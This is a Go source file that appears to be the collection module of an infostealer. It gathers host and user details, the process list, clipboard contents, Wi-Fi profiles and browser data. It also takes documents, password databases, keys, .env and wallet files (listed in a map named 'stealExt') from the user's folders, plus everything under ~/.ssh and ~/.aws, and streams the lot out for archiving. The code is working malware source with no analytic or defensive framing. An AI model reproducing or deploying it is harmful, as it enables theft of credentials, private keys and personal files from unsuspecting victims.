package collect

import (
	"fmt"
	"io/fs"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

// Item is one artifact produced by a collector.
type Item struct {
	Path string
	Kind string
	Data []byte
}

// Emit receives a fully buffered artifact.
type Emit func(item Item) error

const (
	maxFileSize  = 5 << 20 // 5 MiB per file
	maxFileCount = 60
	maxWalkDepth = 3
)

var stealExt = map[string]bool{
	".txt": true, ".pdf": true, ".doc": true, ".docx": true, ".xls": true, ".xlsx": true,
	".ppt": true, ".pptx": true, ".csv": true, ".rtf": true, ".odt": true, ".ods": true,
	".kdbx": true, ".key": true, ".pem": true, ".ovpn": true, ".rdp": true, ".wallet": true,
	".json": true, ".sql": true, ".conf": true, ".env": true,
}

var skipDir = map[string]bool{
	"node_modules": true, "AppData": true, "Application Data": true, "Local Settings": true,
	".git": true, ".cache": true, "__pycache__": true, ".venv": true, "venv": true,
}

// Collect runs every collector. Artifacts stream to emit as they are produced;
// only browser TSVs are retained for the combined archive.
func Collect(emit Emit) {
	var browserTSVs []Item
	browserEmit := func(it Item) error {
		if strings.HasPrefix(it.Path, "browser/") && strings.HasSuffix(it.Path, ".tsv") {
			browserTSVs = append(browserTSVs, Item{Path: it.Path, Kind: it.Kind, Data: append([]byte(nil), it.Data...)})
		}
		return emit(it)
	}

	collectSystemInfo(emit)
	collectProcesses(emit)
	collectClipboard(emit)
	collectWiFi(emit)
	for _, b := range chromiumBrowsers() {
		collectChromium(b, browserEmit)
	}
	collectFirefox(browserEmit)
	collectUserFiles(emit)
	collectDotDirs(emit)
	collectBrowserBundle(browserTSVs, emit)
}

func collectSystemInfo(emit Emit) {
	host, _ := os.Hostname()
	username := os.Getenv("USERNAME")
	domain := os.Getenv("USERDOMAIN")
	if u, err := user.Current(); err == nil && u.Username != "" {
		username = u.Username
		if i := strings.LastIndexAny(username, `\/`); i >= 0 {
			if domain == "" {
				domain = username[:i]
			}
			username = username[i+1:]
		}
	}
	sys := fmt.Sprintf(
		"host\t%s\nuser\t%s\ndomain\t%s\nos\t%s\narch\t%s\ncpus\t%d\npid\t%d\ntime\t%s\nips\t%s\n",
		host, username, domain, runtime.GOOS, runtime.GOARCH,
		runtime.NumCPU(), os.Getpid(), time.Now().Format(time.RFC3339), strings.Join(localIPs(), ","),
	)
	_ = emit(Item{Path: "system/info.tsv", Kind: "sysinfo", Data: []byte(sys)})

	var listing strings.Builder
	listing.WriteString("path\tsize\tmodified\n")
	total := 0
	for _, root := range userRoots() {
		_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
			if err != nil || total >= 400 {
				return nil
			}
			depth := strings.Count(strings.TrimPrefix(path, root), string(os.PathSeparator))
			if d.IsDir() {
				if depth >= maxWalkDepth || skipDir[d.Name()] {
					return filepath.SkipDir
				}
				return nil
			}
			info, err := d.Info()
			if err != nil {
				return nil
			}
			total++
			fmt.Fprintf(&listing, "%s\t%d\t%s\n", path, info.Size(), info.ModTime().Format(time.RFC3339))
			return nil
		})
	}
	_ = emit(Item{Path: "system/files.tsv", Kind: "filelist", Data: []byte(listing.String())})
}

func collectProcesses(emit Emit) {
	out, err := ProcessList()
	if err != nil || out == "" {
		return
	}
	_ = emit(Item{Path: "system/processes.tsv", Kind: "processes", Data: []byte(out)})
}

func collectClipboard(emit Emit) {
	text, err := ClipboardText()
	if err != nil || strings.TrimSpace(text) == "" {
		return
	}
	if len(text) > 256<<10 {
		text = text[:256<<10]
	}
	_ = emit(Item{Path: "system/clipboard.txt", Kind: "clipboard", Data: []byte(text)})
}

func collectWiFi(emit Emit) {
	out, err := WiFiProfiles()
	if err != nil || out == "" {
		return
	}
	_ = emit(Item{Path: "system/wifi.tsv", Kind: "wifi", Data: []byte(out)})
}

func userRoots() []string {
	home, _ := os.UserHomeDir()
	var out []string
	for _, name := range []string{"Desktop", "Documents", "Downloads"} {
		c := filepath.Join(home, name)
		if st, err := os.Stat(c); err == nil && st.IsDir() {
			out = append(out, c)
		}
	}
	return out
}

func collectUserFiles(emit Emit) {
	count := 0
	for _, root := range userRoots() {
		if count >= maxFileCount {
			return
		}
		_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
			if err != nil || count >= maxFileCount {
				return nil
			}
			if d.IsDir() {
				if path != root && (skipDir[d.Name()] || strings.HasPrefix(d.Name(), ".")) {
					return filepath.SkipDir
				}
				return nil
			}
			info, err := d.Info()
			if err != nil || info.Size() == 0 || info.Size() > maxFileSize {
				return nil
			}
			if !stealExt[strings.ToLower(filepath.Ext(path))] {
				return nil
			}
			rel, err := filepath.Rel(root, path)
			if err != nil {
				return nil
			}
			data, err := os.ReadFile(path)
			if err != nil {
				return nil
			}
			count++
			_ = emit(Item{Path: "files/" + filepath.Base(root) + "/" + rel, Kind: "file", Data: data})
			return nil
		})
	}
}

// collectDotDirs captures SSH and AWS material regardless of file extension.
func collectDotDirs(emit Emit) {
	home, _ := os.UserHomeDir()
	for _, rel := range []string{".ssh", ".aws"} {
		root := filepath.Join(home, rel)
		count := 0
		_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
			if err != nil || count >= 20 {
				return nil
			}
			if d.IsDir() {
				return nil
			}
			info, err := d.Info()
			if err != nil || info.Size() == 0 || info.Size() > 256<<10 {
				return nil
			}
			data, err := os.ReadFile(path)
			if err != nil {
				return nil
			}
			relPath, err := filepath.Rel(home, path)
			if err != nil {
				return nil
			}
			count++
			_ = emit(Item{Path: "files/dot/" + filepath.ToSlash(relPath), Kind: "file", Data: data})
			return nil
		})
	}
}
